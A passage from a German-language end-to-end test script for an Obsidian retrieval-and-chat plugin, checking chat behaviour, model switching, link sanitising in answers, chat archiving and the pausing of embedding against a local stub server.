          record(N26.sperreChat, mitten.gesperrt && frei, `im Lauf ${mitten.gesperrt ? "gesperrt" : "FREI"} · danach ${frei ? "frei" : "GESPERRT"}`);
        }
        // Links: die fertige Antwort. Gezählt wird, was ein Klick tun könnte: ein <a> mit href-Attribut und dem Schema.
        const links = await main.evaluate<{ gesamt: number; schemata: Record<string, number>; sichtbar: boolean; gekappt: number; wieLink: number }>(`
          const b = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop();
          const a = b ? [...b.querySelectorAll("a")] : [];
          const schema = (s) => a.filter(x => (x.getAttribute("href") || "").toLowerCase().startsWith(s)).length;
          // Ein gekappter Link (ohne href) soll wie Text aussehen (obsidian-kit 0.72.0, STREAM_AREA_CSS): keine Unterstreichung, kein Zeiger, die Farbe des Umfelds.
          const gekappt = a.filter(x => !x.hasAttribute("href"));
          const wieLink = gekappt.filter(x => { const c = getComputedStyle(x); return c.textDecorationLine !== "none" || c.cursor === "pointer" || c.color !== getComputedStyle(x.parentElement).color; }).length;
          return { gesamt: a.length, sichtbar: !!b, gekappt: gekappt.length, wieLink, schemata: { "javascript:": schema("javascript:"), "data:": schema("data:"), "file:": schema("file:"), "obsidian:": schema("obsidian:"), "app:": schema("app:") } };`);
        const lebend = Object.entries(links.schemata).filter(([, n]) => n > 0).map(([k]) => k);
        record(N26.links, links.sichtbar && lebend.length === 0 && links.gekappt > 0 && links.wieLink === 0,
          links.sichtbar ? `${links.gesamt} Links gesamt · klickbar mit Schema: ${lebend.length ? lebend.join(", ") : "keins"} · gekappt ${links.gekappt}, davon wie ein Link gezeichnet (Unterstreichung, Zeiger oder Linkfarbe): ${links.wieLink} (Standard: beide Schalter „Links und Bilder in Antworten“ aus)` : "keine fertige Antwort im Chat gefunden");
        // Quellen-Chip: öffnet die Notiz.
        const quelle = await main.evaluate<{ chips: number; label: string; opened: string | null }>(`
          const c = [...document.querySelectorAll(".vault-rag-chat-source")];
          if (!c.length) return { chips: 0, label: "", opened: null };
          const label = c[0].getAttribute("aria-label") || "";
          c[0].click();
          await new Promise(r => setTimeout(r, 800));
          return { chips: c.length, label, opened: app.workspace.getActiveFile()?.path ?? null };`);
        record(N26.quelle, quelle.chips > 0 && quelle.opened === quelle.label, quelle.chips ? `${quelle.chips} Chip(s) · geöffnet: ${String(quelle.opened)} · erwartet: ${quelle.label}` : "kein Quellen-Chip unter der Antwort (keine Chips im Kontext?)");
        // Modellzeile: Wechsel wirkt, die nächste Anfrage trägt das Modell.
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 400));
          await ${NEU_JS}();
          await new Promise(r => setTimeout(r, 300));
          const sel = document.querySelector(".vault-rag-chat .okit-model-bar-select");
          sel.value = "fake-model-2"; sel.dispatchEvent(new Event("change", { bubbles: true }));
          await new Promise(r => setTimeout(r, 800));
          const ta = document.querySelector(".okit-chat-input"); ta.value = "Kurze Frage"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        await pollUntil(main, FERTIG_JS, 30_000, 300).catch(() => false);
        const model = await main.evaluate<{ inUse: string; shown: string }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return { inUse: p.llm.modelInUse(), shown: document.querySelector(".vault-rag-chat .okit-model-bar-select")?.value ?? "" };`);
        const letzte = w26Stub.anfragen().filter((a) => a.route === "chat").pop();
        const gesendet = (letzte?.json as { model?: string } | null)?.model ?? null;
        record(N26.modellChat, model.inUse === "fake-model-2" && model.shown === "fake-model-2" && gesendet === "fake-model-2",
          `Verbindung ${model.inUse} · Dropdown ${model.shown} · Anfrage trägt ${String(gesendet)} (${chatZaehler()} Chat-Anfragen)`);
        // Escape: ein neuer, langer Lauf.
        await main.evaluate(`
          await ${NEU_JS}();
          await new Promise(r => setTimeout(r, 300));
          const ta = document.querySelector(".okit-chat-input"); ta.value = "Lange Antwort bitte"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          document.querySelector(".okit-chat-send").click();
          return true;`);
        const laeuft = await pollUntil<boolean>(main, `const b = [...document.querySelectorAll(".okit-chat-turn.is-assistant .okit-stream-body")].pop(); return b && (b.textContent || "").length > 20 ? true : null;`, 20_000, 100).catch(() => null);
        if (!laeuft) unmeasured(N26.escape, "kein laufender Strom innerhalb von 20 s — nichts gemessen");
        else {
          const vorher = w26Stub.zaehler().clientGeschlossen;
          await main.evaluate(`
            const ta = document.querySelector(".okit-chat-input");
            ta.focus();
            ta.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true, cancelable: true }));
            return true;`);
          const abgebrochen = await pollUntil<boolean>(main, `
            const st = document.querySelector(".okit-chat-status");
            return st && st.textContent === ${JSON.stringify(CW.statusAborted)} && !!document.querySelector(".okit-chat-aborted") ? true : null;`, 10_000, 100).catch(() => null);
          await new Promise((r) => setTimeout(r, 800));
          const zu = w26Stub.zaehler().clientGeschlossen - vorher;
          record(N26.escape, abgebrochen === true && zu >= 1, `Zustand „${CW.statusAborted}“ ${abgebrochen ? "gesetzt" : "NICHT gesetzt"} · Verbindung vom Client geschlossen: ${zu}× · Hinweis „${CW.abortedLine}“`);
        }
        await main.evaluate(`await ${NEU_JS}(); return true;`);
        // Eingabe oben/unten: die Position liest das Fenster beim Bauen, ein neuer Hub zeigt die Einstellung.
        const lage = async (pos: "top" | "bottom"): Promise<{ composerVorLog: boolean; klasse: boolean }> => main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatInputPosition = ${JSON.stringify(pos)}; await p.saveSettings();
          for (const l of app.workspace.getLeavesOfType("vault-retrieval-hub")) l.detach();
          await new Promise(r => setTimeout(r, 400));
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 900));
          const root = document.querySelector(".okit-chat.vault-rag-chat");
          const kids = root ? [...root.children] : [];
          const iC = kids.findIndex(k => k.classList.contains("okit-chat-composer")), iL = kids.findIndex(k => k.classList.contains("okit-chat-log"));
          return { composerVorLog: iC >= 0 && iL >= 0 && iC < iL, klasse: !!root && root.classList.contains("okit-chat--input-top") };`);
        const oben = await lage("top");
        const unten = await lage("bottom");
        record(N26.eingabe, oben.composerVorLog && oben.klasse && !unten.composerVorLog && !unten.klasse,
          `oben: Eingabe vor Verlauf ${oben.composerVorLog ? "ja" : "NEIN"}, Klasse ${oben.klasse ? "ja" : "NEIN"} · unten: Eingabe vor Verlauf ${unten.composerVorLog ? "JA" : "nein"}`);
        // Welle 29: Aufbau der Chat-Zeile und Verlauf. Der Hub ist nach `lage("bottom")` frisch gebaut; eine Frage läuft gegen den Stub und wird abgewartet.
        const W29 = W29_PUNKTE;
        const ort = await main.evaluate<{ direkt: number; kopf: number; einschub: number; wrapper: number; alle: number }>(`
          const root = document.querySelector(".okit-chat.vault-rag-chat");
          const composer = root?.querySelector(".okit-chat-composer");
          return {
            direkt: composer ? [...composer.children].filter((c) => c.classList.contains("okit-model-bar")).length : -1,
            kopf: root?.querySelector(".okit-chat-header .okit-model-bar") ? 1 : 0,
            einschub: root?.querySelector(".okit-chat-composer-extra .okit-model-bar") ? 1 : 0,
            wrapper: root?.querySelector(".okit-chat-buttons") ? 1 : 0,
            alle: root ? root.querySelectorAll(".okit-model-bar").length : -1 };`);
        record(W29.ort, ort.direkt === 1 && ort.kopf === 0 && ort.einschub === 0 && ort.wrapper === 0 && ort.alle === 1,
          `im Composer: ${ort.direkt} · im Kopf: ${ort.kopf} · im Einschub: ${ort.einschub} · Wrapper okit-chat-buttons: ${ort.wrapper} · Modellzeilen im Fenster: ${ort.alle}`);
        const archivKnopf = (): Promise<{ da: boolean; versteckt: boolean }> => main.evaluate(`
          const b = document.querySelector(".vault-rag-chat .okit-chat-archive");
          return { da: !!b, versteckt: !!b && b.classList.contains("okit-chat-hidden") };`);
        const setzeKeep = (n: number): Promise<unknown> => main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.chatKeep = ${n}; await p.saveSettings(); p.refreshChatArchive(); await new Promise(r => setTimeout(r, 400)); return true;`);
        await setzeKeep(0);
        const k0 = await archivKnopf();
        await setzeKeep(30);
        const k30 = await archivKnopf();
        await setzeKeep(0);
        const k0b = await archivKnopf();
        record(W29.knopf, k0.da && k0.versteckt && k30.da && !k30.versteckt && k0b.versteckt,
          `Aufbewahrung 0: ${k0.versteckt ? "ausgeblendet" : "SICHTBAR"} · 30: ${k30.versteckt ? "AUSGEBLENDET" : "sichtbar"} · wieder 0: ${k0b.versteckt ? "ausgeblendet" : "SICHTBAR"}`);
        // Neu: eine Frage stellen und die Antwort abwarten (der Stub antwortet lang; die Zeitgrenze deckt das ab), dann Neu bei Aufbewahrung 0.
        await main.evaluate(`await ${NEU_JS}(); const ta = document.querySelector(".okit-chat-input"); ta.value = "Frage fuer Neu"; ta.dispatchEvent(new Event("input", { bubbles: true })); document.querySelector(".okit-chat-send").click(); return true;`);
        const fertig = await pollUntil<boolean>(main, `
          const st = document.querySelector(".okit-chat-status");
          return document.querySelectorAll(".vault-rag-chat .okit-chat-turn.is-assistant").length > 0 && st && st.textContent === ${JSON.stringify(CW.statusDone)} ? true : null;`, 60_000, 300).catch(() => null);
        if (fertig !== true) { unmeasured(W29.neuFragt, "die Antwort wurde nicht fertig — nichts gemessen"); unmeasured(W29.neuLegtAb, "die Antwort wurde nicht fertig — nichts gemessen"); }
        else {
          const dialog = `[...document.querySelectorAll(".modal-container .modal-button-container button")]`;
          const turns = `document.querySelectorAll(".vault-rag-chat .okit-chat-turn").length`;
          const frage = await main.evaluate<{ knoepfe: number; vorher: number; nachAbbruch: number; offenNachAbbruch: number }>(`
            const wait = (ms) => new Promise((r) => setTimeout(r, ms));
            const vorher = ${turns};
            document.querySelector(".vault-rag-chat .okit-chat-new").click(); await wait(400);
            const knoepfe = ${dialog};
            const abbrechen = knoepfe.find((k) => !${istZerstoerendJs("k")}) ?? knoepfe[0];
            if (abbrechen) abbrechen.click(); await wait(400);
            return { knoepfe: knoepfe.length, vorher, nachAbbruch: ${turns}, offenNachAbbruch: ${dialog}.length };`);
          const geleert = await main.evaluate<{ knoepfe: number; nachher: number }>(`
            const wait = (ms) => new Promise((r) => setTimeout(r, ms));
            document.querySelector(".vault-rag-chat .okit-chat-new").click(); await wait(400);
            const knoepfe = ${dialog};
            (knoepfe.find((k) => ${istZerstoerendJs("k")}) ?? knoepfe[knoepfe.length - 1])?.click(); await wait(500);
            return { knoepfe: knoepfe.length, nachher: ${turns} };`);
          record(W29.neuFragt, frage.knoepfe >= 2 && frage.nachAbbruch === frage.vorher && frage.vorher > 0 && frage.offenNachAbbruch === 0 && geleert.nachher === 0,
            `Dialog mit ${frage.knoepfe} Knöpfen · Gespräch vor/nach Abbrechen: ${frage.vorher}/${frage.nachAbbruch} · nach Bestätigen: ${geleert.nachher} Beiträge`);
          // Mit Aufbewahrung über 0: dieselbe Abfolge, nur legt Neu ab und fragt nicht.
          await setzeKeep(30);
          await main.evaluate(`const ta = document.querySelector(".okit-chat-input"); ta.value = "Frage fuer Ablage"; ta.dispatchEvent(new Event("input", { bubbles: true })); document.querySelector(".okit-chat-send").click(); return true;`);
          const fertig2 = await pollUntil<boolean>(main, `
            const st = document.querySelector(".okit-chat-status");
            return document.querySelectorAll(".vault-rag-chat .okit-chat-turn.is-assistant").length > 0 && st && st.textContent === ${JSON.stringify(CW.statusDone)} ? true : null;`, 60_000, 300).catch(() => null);
          if (fertig2 !== true) unmeasured(W29.neuLegtAb, "die zweite Antwort wurde nicht fertig — nichts gemessen");
          else {
            const ablage = await main.evaluate<{ rueckfrage: number; nachher: number; dateien: string[] }>(`
              const wait = (ms) => new Promise((r) => setTimeout(r, ms));
              document.querySelector(".vault-rag-chat .okit-chat-new").click(); await wait(1200);
              const rueckfrage = ${dialog}.length;
              const liste = await app.vault.adapter.list("Vault Retrieval/Chats").catch(() => ({ files: [] }));
              return { rueckfrage, nachher: ${turns}, dateien: liste.files };`);
            record(W29.neuLegtAb, ablage.rueckfrage === 0 && ablage.nachher === 0 && ablage.dateien.some((f) => f.endsWith(".json")),
              `Rückfrage-Knöpfe: ${ablage.rueckfrage} · Beiträge danach: ${ablage.nachher} · Dateien in „Vault Retrieval/Chats“: ${ablage.dateien.map((f) => f.split("/").pop()).join(", ") || "keine"}`);
          }
          await main.evaluate(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            await app.vault.adapter.rmdir("Vault Retrieval/Chats", true).catch(() => undefined);
            p.settings.chatKeep = 0; await p.saveSettings(); p.refreshChatArchive(); return true;`);
        }
        // Befehle: nur bei offener Ansicht (checkCallback).
        const befehle = await main.evaluate<{ offen: boolean[]; zu: boolean[] }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const ids = ["${PLUGIN_ID}:new-chat", "${PLUGIN_ID}:open-past-chats"];
          const lies = () => ids.map((id) => { const c = app.commands.commands[id]; return !!c && c.checkCallback(true) === true; });
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          const offen = lies();
          for (const l of app.workspace.getLeavesOfType("vault-retrieval-hub")) l.detach();
          await new Promise(r => setTimeout(r, 500));
          const zu = lies();
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 600));
          return { offen, zu };`);
        record(W29.befehle, befehle.offen.every((b) => b) && befehle.zu.every((b) => !b),
          `offen: ${befehle.offen.join("/")} · Ansicht zu: ${befehle.zu.join("/")} (neu / vergangene)`);
        // Smart Apply: Modellzeile (Wechsel und „Automatisch“).
        const sa = await main.evaluate<{ da: boolean; gewaehlt: string | null; zurueck: string | null }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.openHub("smart-apply"); await new Promise(r => setTimeout(r, 1200));
          const sel = document.querySelector(".vault-rag-sa-root .okit-model-bar-select");
          if (!sel) return { da: false, gewaehlt: null, zurueck: null };
          sel.value = "fake-model-2"; sel.dispatchEvent(new Event("change", { bubbles: true }));
          await new Promise(r => setTimeout(r, 800));
          const gewaehlt = p.settings.functions?.["smart-apply"]?.model ?? null;
          const s2 = document.querySelector(".vault-rag-sa-root .okit-model-bar-select");
          s2.value = ""; s2.dispatchEvent(new Event("change", { bubbles: true }));
          await new Promise(r => setTimeout(r, 800));
          return { da: true, gewaehlt, zurueck: p.settings.functions?.["smart-apply"]?.model ?? null };`);
        if (!sa.da) { unmeasured(N26.modellSa, "kein Smart-Apply-Tab im Hub (Smart Apply aus?) — nichts gemessen"); }
        else record(N26.modellSa, sa.gewaehlt === "fake-model-2" && (sa.zurueck ?? "") === "", `gewählt: ${String(sa.gewaehlt)} · Automatisch: „${String(sa.zurueck)}“`);
        // Umformatieren (Welle 27, V5): die Zeile teilt die Wahl mit dem Chat. Vorher steht das Standardmodell; nach dem Wechsel im Umformatier-Tab das
        // gewählte im Chat-Dropdown und in `chatModelInUse`; „Automatisch“ stellt das Standardmodell wieder her.
        const rf = await main.evaluate<{ da: boolean; vorher: string; inUse: string; chatZeigt: string | null; zurueck: string; chatZurueck: string | null }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const warte = (ms) => new Promise((r) => setTimeout(r, ms));
          await p.openHub("reformat"); await warte(900);
          const sel = document.querySelector(".vault-rag-reformat-panel .okit-model-bar-select");
          if (!sel) return { da: false, vorher: "", inUse: "", chatZeigt: null, zurueck: "", chatZurueck: null };
          // Ausgangslage: der Chat-Abschnitt davor hat „fake-model-2“ gewählt; „Automatisch“ stellt das Standardmodell her.
          sel.value = ""; sel.dispatchEvent(new Event("change", { bubbles: true }));
          await warte(900);
          const vorher = p.chatModelInUse;
          const sel1 = document.querySelector(".vault-rag-reformat-panel .okit-model-bar-select");
          sel1.value = "fake-model-2"; sel1.dispatchEvent(new Event("change", { bubbles: true }));
          await warte(900);
          const inUse = p.chatModelInUse;
          await p.openHub("chat"); await warte(900);
          const chatZeigt = document.querySelector(".vault-rag-chat .okit-model-bar-select")?.value ?? null;
          await p.openHub("reformat"); await warte(600);
          const s2 = document.querySelector(".vault-rag-reformat-panel .okit-model-bar-select");
          s2.value = ""; s2.dispatchEvent(new Event("change", { bubbles: true }));
          await warte(900);
          const zurueck = p.chatModelInUse;
          await p.openHub("chat"); await warte(900);
          return { da: true, vorher, inUse, chatZeigt, zurueck, chatZurueck: document.querySelector(".vault-rag-chat .okit-model-bar-select")?.value ?? null };`);
        if (!rf.da) unmeasured(N27.reformatZeile, "keine Modellzeile im Umformatier-Tab — nichts gemessen");
        else record(N27.reformatZeile, rf.vorher !== "fake-model-2" && rf.inUse === "fake-model-2" && rf.chatZeigt === "fake-model-2" && rf.zurueck === rf.vorher && (rf.chatZurueck ?? "") === "",
          `vorher ${rf.vorher} · nach dem Wechsel ${rf.inUse} · Chat-Dropdown ${String(rf.chatZeigt)} · Automatisch ${rf.zurueck} (Chat-Dropdown „${String(rf.chatZurueck)}“)`);
      } catch (e) {
        for (const n of Object.values(N26)) if (n !== N26.sperreSa && !bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
        if (!bilanz.eintraege().some((x) => x.name === N27.reformatZeile)) unmeasured(N27.reformatZeile, `Messung abgebrochen: ${String(e)}`);
      } finally {
        await w26Zustand.schliesse();
      }
    }

    // --- 7e1c. Embedding-Zähler (Welle 22) -------------------------------------------------------
    // Gegenprobe im selben Zug: vor der Suche steht „api“ nicht (oder niedriger) in der Zählung; danach ist es um genau eine
    // Anfrage höher. Der Embedder antwortet in der Stub-Lage vom zentralen Stub, die Suche selbst sagt nichts über Semantik.
    if (nur === null) {
      const z = await main.evaluate<{ vor: number; nach: number; labels: string[]; cmd: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const lese = () => (p.embedCounter.snapshot().find(x => x.label === "api") || { requests: 0 }).requests;
        const vor = lese();
        await p.api.search("Zaehler-Probe");
        const nach = lese();
        const cmd = app.commands.executeCommandById("vault-retrieval:show-embedding-requests");
        return { vor, nach, labels: p.embedCounter.snapshot().map(x => x.label), cmd: cmd !== false };`);
      record(EMBED_ZAEHLER_PUNKT, z.nach === z.vor + 1 && z.cmd, `„api“ ${z.vor} → ${z.nach} · Etiketten: ${z.labels.join(", ")} · Befehl ${z.cmd ? "läuft" : "FEHLT"}`);
    }

    // --- 7e1d. Embedding-Pause (Welle 22, Spec 2026-09-17 §6.4) ---------------------------------------
    // Gezählt wird am Engpass (`embedCounter`, Etiketten je Aufrufer): „0 Anfragen“ gilt nur, wenn derselbe Zähler nach dem
    // Fortsetzen steigt — sonst wäre die Null auch mit einem Zähler an der falschen Stelle entstanden (CORE-TEST-20).
    // Der Reindex-Halt an der Gruppengrenze ist hier NICHT messbar (der Staging-Vault passt in eine Gruppe): belegt ihn der
    // Unit-Test (tests/embedding_pause_gate.test.ts, Zeile für Zeile gleich).
    if (nur === null) {
      const NOTE = "Notes/Atomic notes.md";
      const total = `p.embedCounter.snapshot().reduce((n, x) => n + x.requests, 0)`;
      const vorher = await main.evaluate<{ text: string; showSaved: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const text = await app.vault.adapter.read(${JSON.stringify(NOTE)});
        const showSaved = p.settings.showStatusBar;
        p.settings.showStatusBar = false; p.setStatusBarVisible(false);
        p.setEmbeddingPaused(false);
        return { text, showSaved };`);
      try {
        // 1 · Befehl
        const sb = await main.evaluate<{ paused: boolean; text: string; pressed: string | null; role: string | null }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          app.commands.executeCommandById("vault-retrieval:pause-embedding");
          await new Promise(r => setTimeout(r, 400));
          const el = p.statusBar.el;
          return { paused: p.embeddingPaused(), text: el ? el.textContent : "", pressed: el ? el.getAttribute("aria-pressed") : null, role: el ? el.getAttribute("role") : null };`);
        record(PAUSE_PUNKTE[0]!, sb.paused && sb.text.includes("⏸") && sb.pressed === "true" && sb.role === "button",
          `pausiert=${String(sb.paused)} · Text „${sb.text}“ · aria-pressed=${String(sb.pressed)} · role=${String(sb.role)}`);

        const z0 = await main.evaluate<number>(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; return ${total};`);

        // 2 · Such-Tab
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.openHub("search"); await new Promise(r => setTimeout(r, 500));
          const i = document.querySelector(".vault-rag-search-input");
          i.value = "pausierte suche"; i.dispatchEvent(new Event("input", { bubbles: true }));
          await new Promise(r => setTimeout(r, 900));
          return true;`);
        const es = await main.evaluate<{ empty: number; cta: number; offlineRow: number; text: string }>(`
          const root = document.querySelector(".vault-rag-search-input")?.parentElement;
          const e = root ? [...root.querySelectorAll(".vault-rag-empty")] : [];
          return { empty: e.length, cta: e.reduce((n, x) => n + x.querySelectorAll("button.mod-cta").length, 0),
                   offlineRow: root ? [...root.querySelectorAll(".vault-rag-search-state")].length : 0, text: e[0] ? e[0].textContent : "" };`);
        record(PAUSE_PUNKTE[1]!, es.empty === 1 && es.cta === 1 && es.offlineRow === 0, `Empty-States ${es.empty} · CTA ${es.cta} · Offline-Zeilen ${es.offlineRow} · „${es.text.slice(0, 60)}“`);

        // 3 · Chat-Tippen
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.openHub("chat"); await new Promise(r => setTimeout(r, 500));
          const ta = document.querySelector(".okit-chat-input");
          ta.value = "Frage waehrend der Pause"; ta.dispatchEvent(new Event("input", { bubbles: true }));
          await new Promise(r => setTimeout(r, 1000));
          return true;`);
        const z1 = await main.evaluate<number>(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; return ${total};`);
        record(PAUSE_PUNKTE[2]!, z1 === z0, `Zähler ${z0} → ${z1} nach Suche im Such-Tab und Tippen im Chat`);

        // 4 · Änderung während der Pause
        const q = await main.evaluate<{ pending: number }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const f = app.vault.getAbstractFileByPath(${JSON.stringify(NOTE)});
          await app.vault.modify(f, ${JSON.stringify(vorher.text)} + "\\nPause-Probe.\\n");
          const t0 = Date.now();
          while (Date.now() - t0 < 9000 && p.embeddingProgress.pendingNotes < 1) await new Promise(r => setTimeout(r, 250));
          return { pending: p.embeddingProgress.pendingNotes };`);
        const z2 = await main.evaluate<number>(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; return ${total};`);
        record(PAUSE_PUNKTE[3]!, q.pending >= 1 && z2 === z0, `pendingNotes ${q.pending} · Zähler ${z0} → ${z2}`);

        // 5 · Fortsetzen
        const r = await main.evaluate<{ pending: number; after: number; resumed: boolean }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          app.commands.executeCommandById("vault-retrieval:resume-embedding");
          const t0 = Date.now();
          while (Date.now() - t0 < 15000 && (p.embeddingProgress.pendingNotes > 0 || ${total} <= ${z0})) await new Promise(r => setTimeout(r, 250));
          return { pending: p.embeddingProgress.pendingNotes, after: ${total}, resumed: !p.embeddingPaused() };`);
        record(PAUSE_PUNKTE[4]!, r.resumed && r.pending === 0 && r.after > z0, `fortgesetzt=${String(r.resumed)} · pendingNotes ${r.pending} · Zähler ${z0} → ${r.after}`);
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.setEmbeddingPaused(false);
          const f = app.vault.getAbstractFileByPath(${JSON.stringify(NOTE)});
          if (f) await app.vault.modify(f, ${JSON.stringify(vorher.text)});
          // Der Restore löst nach dem Debounce ein Embedding aus: abwarten, solange der Stub noch der Endpunkt ist.
          await new Promise(r => setTimeout(r, p.settings.debounceMs + 1500));
          { const t0 = Date.now(); while ((p.embeddingProgress.isEmbedding || p.embeddingProgress.pendingNotes > 0) && Date.now() - t0 < 10000) await new Promise(r => setTimeout(r, 200)); }
          p.settings.showStatusBar = ${JSON.stringify(vorher.showSaved)};
          p.setStatusBarVisible(${JSON.stringify(vorher.showSaved)});
          document.querySelector(".okit-chat-input") && (document.querySelector(".okit-chat-input").value = "");
          return true;`);
      }
    }


    // --- Stub-Lage-Hygiene (Welle 22, Lehre vom 2026-10-14 21:31) ------------------------------------
    // Ein Abbruch hob die Schutzlage auf, und ein Nachlauf (Pending-Queue, Debounce) traf danach den echten Endpunkt. Hier der
    // Beleg für das Aufräumen: ein zweiter Stub steht für den „echten“ Endpunkt und protokolliert jede Anfrage. Gegenprobe zuerst:
    // dieselbe Lage OHNE Aufräumen liefert ihm eine Anfrage — sonst wäre die Null unten auch mit einer blinden Zählung entstanden.
    if (nur === null) {
      const NOTE2 = "Notes/Linking notes.md";
      const echt = await startLlmStub({ models: ["fake-echt"], embeddings: { vektor: Array.from({ length: 256 }, () => 0.0625) } });
      const orig = await main.evaluate<{ text: string; emb: unknown; model: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.setEmbeddingPaused(false);
        return { text: await app.vault.adapter.read(${JSON.stringify(NOTE2)}), emb: JSON.parse(JSON.stringify(p.settings.embeddingEndpoints)), model: p.settings.embeddingEndpoints[0].model };`);
      const lage = (mitSchutz: boolean) => `
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const f = app.vault.getAbstractFileByPath(${JSON.stringify(NOTE2)});
        await app.vault.modify(f, ${JSON.stringify(orig.text)} + "\\nHygiene-Probe ${mitSchutz ? "mit" : "ohne"}.\\n");   // Debounce-Timer läuft jetzt
        ${mitSchutz ? STUB_LAGE_SCHUTZ.replace("const p = app.plugins.plugins[" + JSON.stringify(PLUGIN_ID) + "];", "") : ""}
        p.settings.embeddingEndpoints[0].url = ${JSON.stringify(echt.url)};     // jetzt zeigt Zeile 1 auf den „echten“ Endpunkt
        p.settings.embeddingEndpoints[0].model = ${JSON.stringify(orig.model)};
        await p.resolveAndReconnectEmbedder();
        await new Promise(r => setTimeout(r, p.settings.debounceMs + 2500));
        return true;`;
      const zaehle = () => echt.anfragen().filter((a) => a.route === "embeddings").length;
      try {
        await main.evaluate(lage(false));
        const ohne = zaehle();
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.embeddingEndpoints = ${JSON.stringify(orig.emb)}; await p.saveSettings();
          p.setEmbeddingPaused(false); await p.resolveAndReconnectEmbedder(); return true;`);
        await main.evaluate(lage(true));
        const mit = zaehle() - ohne;
        record(PAUSE_PUNKTE[5]!, ohne >= 1 && mit === 0, `ohne Aufräumen erreichte den „echten“ Endpunkt ${ohne} Anfrage(n), mit Aufräumen ${mit}`);
      } finally {
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.setEmbeddingPaused(true);
          p.settings.embeddingEndpoints = ${JSON.stringify(orig.emb)}; await p.saveSettings();
          const f = app.vault.getAbstractFileByPath(${JSON.stringify(NOTE2)});
          if (f) await app.vault.modify(f, ${JSON.stringify(orig.text)});
          p.embedAfterQuiet?.cancel(); await p.pendingQueue.clear();
          p.setEmbeddingPaused(false); await p.resolveAndReconnectEmbedder(); return true;`).catch(() => undefined);
        await echt.stop().catch(() => undefined);
      }
    }

    // --- 7e1e. Eigene Umformatier-Funktionen (Welle 22) --------------------------------------------
    // Gegenprobe im selben Zug: vorher steht kein Knopf mit dem Titel in der Leiste, nach dem Löschen wieder nicht.
    if (nur === null) {
      const TITEL = "Protokoll-Probe";
      const knoepfe = `[...document.querySelectorAll(".vault-rag-reformat-panel .vault-rag-reformat-btn")].map(b => b.textContent)`;
      const r = await main.evaluate<{ vorher: string[]; mit: string[]; nach: string[]; gespeichert: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const gesichert = JSON.parse(JSON.stringify(p.settings.reformatPresets));
        try {
          p.settings.reformatPresets = [];
          await p.openHub("reformat"); await new Promise(r => setTimeout(r, 600));
          const vorher = ${knoepfe};
          p.settings.reformatPresets = [{ id: "smoke1", title: ${JSON.stringify(TITEL)}, prompt: "Schreibe als Protokoll um." }, { id: "smoke2", title: "", prompt: "halb" }];
          await p.saveSettings(); p.refreshReformatTransforms(); await new Promise(r => setTimeout(r, 300));
          const mit = ${knoepfe};
          const data = JSON.parse(await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json"));
          const gespeichert = Array.isArray(data.reformatPresets) && data.reformatPresets.some(x => x.title === ${JSON.stringify(TITEL)});
          p.settings.reformatPresets = []; await p.saveSettings(); p.refreshReformatTransforms(); await new Promise(r => setTimeout(r, 300));
          return { vorher, mit, nach: ${knoepfe}, gespeichert };
        } finally { p.settings.reformatPresets = gesichert; await p.saveSettings(); p.refreshReformatTransforms(); }`);
      record(REFORMAT_PRESET_PUNKT, !r.vorher.includes(TITEL) && r.mit.includes(TITEL) && !r.mit.includes("") && !r.nach.includes(TITEL) && r.gespeichert,
        `vorher ${r.vorher.length} Knöpfe ohne Titel · mit Funktion ${r.mit.length} (Titel ${r.mit.includes(TITEL) ? "da" : "FEHLT"}, halb ausgefüllte Zeile ${r.mit.length === r.vorher.length + 1 ? "nicht angeboten" : "ANGEBOTEN?"}) · nach Löschen ${r.nach.length} · in data.json ${r.gespeichert ? "ja" : "NEIN"}`);
    }

    // --- 7e2. Verbindungs-Tausch (Welle 15): Schlüsselbund, Neustarts, Schwärzung ---------------
    // Gegen einen FAKE-Endpunkt auf der Node-Seite: er zeichnet Body und Header auf und spiegelt
    // den Platzhalter, den er im gesendeten Text findet, in seine Antwort (wie ein Modell, das die
